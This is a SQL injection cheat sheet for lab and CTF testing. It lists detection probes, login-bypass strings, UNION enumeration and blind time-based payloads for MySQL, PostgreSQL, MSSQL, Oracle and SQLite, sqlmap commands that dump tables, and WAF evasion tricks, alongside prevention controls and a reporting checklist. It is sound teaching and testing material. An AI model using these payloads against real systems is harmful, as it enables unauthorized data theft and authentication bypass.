# SQL Injection Cheat Sheet

**WebSleuth** · Web & API Security Cheatsheets

> Use only on authorized targets (your lab, TryHackMe, HackTheBox, or systems you own).

Classic reference for detecting and confirming SQL injection, with DBMS-specific payloads and prevention guidance. Prefer **manual confirmation** in Repeater, then optional `sqlmap` in labs.

---

## 1. Types overview

| Type | Channel | Notes |
|------|---------|-------|
| **In-band (error)** | Errors in response | Easiest to spot; verbose DB messages |
| **In-band (UNION)** | Data in response body | Needs matching column count/types |
| **Blind (boolean)** | True/false behavior | Content or status differs |
| **Blind (time-based)** | Response delay | `SLEEP` / `WAITFOR` / `pg_sleep` |
| **Out-of-band (OOB)** | DNS/HTTP callback | When no in-band channel (lab collaborator) |

---

## 2. Detection probes

Inject into parameters, headers, cookies, JSON values, and order-by fields (carefully, one at a time).

```text
'
''
"
`'
')
"))
'--
' OR '1'='1
' OR '1'='1'--
1 OR 1=1
1' ORDER BY 1--
```

**Signals:** SQL errors, unusual status, content length change, login success without valid password, time delay.

Always URL-encode when the client or proxy requires it (`'` → `%27`).

---

## 3. Authentication bypass (lab login forms)

```sql
' OR '1'='1
' OR '1'='1'--
' OR '1'='1'/*
' OR 1=1--
admin'--
admin' #
' OR 'x'='x
') OR ('1'='1
```

These are **reference patterns** for intentionally vulnerable labs (e.g. DVWA, SQLi rooms). Production apps with parameterized queries will not accept them.

---

## 4. UNION-based enumeration

### Column count

```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
-- increase until error; last success = column count
```

Or:

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
```

### Find displayable columns

```sql
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--
' UNION SELECT NULL,NULL,'a'--
```

### Useful metadata (examples)

**MySQL**

```sql
' UNION SELECT NULL,version(),NULL--
' UNION SELECT NULL,database(),NULL--
' UNION SELECT NULL,user(),NULL--
' UNION SELECT NULL,table_name,NULL FROM information_schema.tables--
' UNION SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_name='users'--
```

**PostgreSQL**

```sql
' UNION SELECT NULL,version(),NULL--
' UNION SELECT NULL,current_database(),NULL--
' UNION SELECT NULL,tablename,NULL FROM pg_catalog.pg_tables--
```

**MSSQL**

```sql
' UNION SELECT NULL,@@version,NULL--
' UNION SELECT NULL,db_name(),NULL--
' UNION SELECT NULL,name,NULL FROM sysobjects WHERE xtype='U'--
```

**Oracle**

```sql
' UNION SELECT NULL,banner,NULL FROM v$version--
' UNION SELECT NULL,table_name,NULL FROM all_tables--
```

**SQLite**

```sql
' UNION SELECT NULL,sqlite_version(),NULL--
' UNION SELECT NULL,name,NULL FROM sqlite_master WHERE type='table'--
```

---

## 5. Blind techniques

### Boolean

```sql
' AND 1=1--
' AND 1=2--
' AND SUBSTRING(username,1,1)='a'--
' AND LENGTH(database())>1--
```

Compare response body / length / status between true and false.

### Time-based

| DBMS | Example |
|------|---------|
| MySQL | `' AND SLEEP(5)--` |
| PostgreSQL | `'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--` |
| MSSQL | `'; WAITFOR DELAY '0:0:5'--` |
| Oracle | `' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1--` |
| SQLite | `' AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(100000000/2))))--` (heavy; lab only) |

Keep delays modest on shared lab platforms.

---

## 6. Out-of-band (high level)

Used when the app does not reflect errors or content. Techniques are DBMS- and environment-specific (e.g. MSSQL `xp_dirtree`, Oracle `UTL_HTTP`, MySQL into outfile / DNS — many require elevated privileges or special configs).

In professional testing: use a **collaborator** / controlled listener you own, confirm DNS/HTTP callbacks, document evidence. Prefer less invasive in-band proofs when available.

---

## 7. sqlmap quick reference (labs)

```bash
# Basic
sqlmap -u "https://lab/item?id=1" --batch

# POST data
sqlmap -u "https://lab/login" --data="user=a&pass=b" --batch

# Cookie / header
sqlmap -u "https://lab/" --cookie="sid=abc" -p sid --batch

# Request file from Burp
sqlmap -r req.txt --batch

# DBMS hint / technique
sqlmap -u "URL" --dbms=mysql --technique=BU --batch

# Enumerate
sqlmap -u "URL" --dbs --batch
sqlmap -u "URL" -D appdb --tables --batch
sqlmap -u "URL" -D appdb -T users --columns --batch
sqlmap -u "URL" -D appdb -T users --dump --batch

# Level / risk (higher = more tests; use carefully)
sqlmap -u "URL" --level=3 --risk=2 --batch
```

**Ethics:** only against authorized labs; respect HTM/HTB rules; avoid destructive options (`--os-shell`, file writes) unless the room explicitly allows and you understand the impact.

---

## 8. WAF / filter evasion notes (educational)

Applications may filter keywords. Common **lab** ideas (not a bypass guarantee):

| Idea | Example concept |
|------|-----------------|
| Case variation | `UnIoN SeLeCt` |
| Comments | `UN/**/ION SEL/**/ECT` |
| Encoding | URL encoding, double encoding |
| Whitespace alternatives | tabs, comments instead of spaces |
| Inline comments (MySQL) | `/*!UNION*/` |

Modern WAFs and parameterized queries are the real control — evasion knowledge helps **understand** defenses, not defeat them on unauthorized systems.

---

## 9. Prevention (put this in every SQLi report)

| Control | Detail |
|---------|--------|
| **Parameterized queries / prepared statements** | Primary fix — never concatenate user input into SQL |
| **ORM careful use** | Avoid raw string SQL; still validate IDs / sort fields |
| **Least privilege DB user** | App account cannot drop DBs or read unrelated schemas |
| **Allowlist** | For dynamic sort/column names (cannot bind identifiers easily) |
| **Input validation** | Defense in depth; not a substitute for parameterization |
| **Error handling** | Generic client errors; detailed logs server-side only |
| **WAF** | Extra layer; does not replace secure coding |

**Secure pattern (conceptual):**

```text
query = "SELECT id, name FROM items WHERE id = ?"
execute(query, [user_supplied_id])
```

---

## 10. Reporting checklist

- [ ] Parameter / injection point
- [ ] Type (error / union / boolean / time)
- [ ] DBMS if identified
- [ ] Proof (screenshot or request/response; redact secrets)
- [ ] Impact (auth bypass, data read, etc.)
- [ ] Remediation: parameterized queries + least privilege

---

Made by Shadow Mimo · Follow me on TryHackMe & HackTheBox
